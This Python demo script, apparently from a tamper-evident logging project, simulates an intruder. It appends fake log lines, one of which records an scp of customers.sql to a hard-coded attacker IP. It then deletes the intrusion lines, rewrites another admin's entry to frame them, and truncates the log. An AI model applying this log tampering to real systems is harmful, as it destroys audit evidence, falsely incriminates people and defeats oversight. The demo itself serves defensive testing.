"""Demo attacker: breaks in, then tries to cover their tracks in the log.

    python scripts/attack.py demo/auth.log intrude   # append the malicious login (gets sealed)
    python scripts/attack.py demo/auth.log cover     # delete the intrusion lines, edit another line
    python scripts/attack.py demo/auth.log truncate --keep 50
"""
import argparse
from datetime import datetime

ATTACKER_IP = "185.220.101.7"


def intrude(path: str, host: str) -> None:
    ts = datetime.now().strftime("%b %d %H:%M:%S")
    with open(path, "a") as f:
        f.write(f"{ts} {host} sshd[31337]: Accepted password for root from {ATTACKER_IP} port 51515 ssh2\n")
        f.write(f"{ts} {host} sudo[31338]: root : TTY=pts/3 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/scp /srv/db/customers.sql {ATTACKER_IP}:/tmp/\n")
    print(f"[attacker] logged in as root from {ATTACKER_IP} and exfiltrated customers.sql")


def cover(path: str) -> None:
    with open(path) as f:
        lines = f.readlines()
    kept = [l for l in lines if ATTACKER_IP not in l]
    removed = len(lines) - len(kept)
    # Also make a legitimate admin look responsible for a restart.
    for i, l in enumerate(kept):
        if "COMMAND=/usr/bin/systemctl restart app" in l:
            kept[i] = l.replace("restart app", "stop firewalld")
            print(f"[attacker] edited line {i + 1} to frame another user")
            break
    with open(path, "w") as f:
        f.writelines(kept)
    print(f"[attacker] deleted {removed} line(s) mentioning {ATTACKER_IP}")


def truncate(path: str, keep: int) -> None:
    with open(path) as f:
        lines = f.readlines()
    with open(path, "w") as f:
        f.writelines(lines[:keep])
    print(f"[attacker] truncated log to {keep} lines (was {len(lines)})")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("log")
    ap.add_argument("action", choices=["intrude", "cover", "truncate"])
    ap.add_argument("--host", default="web-01")
    ap.add_argument("--keep", type=int, default=50)
    a = ap.parse_args()
    {"intrude": lambda: intrude(a.log, a.host), "cover": lambda: cover(a.log),
     "truncate": lambda: truncate(a.log, a.keep)}[a.action]()


if __name__ == "__main__":
    main()
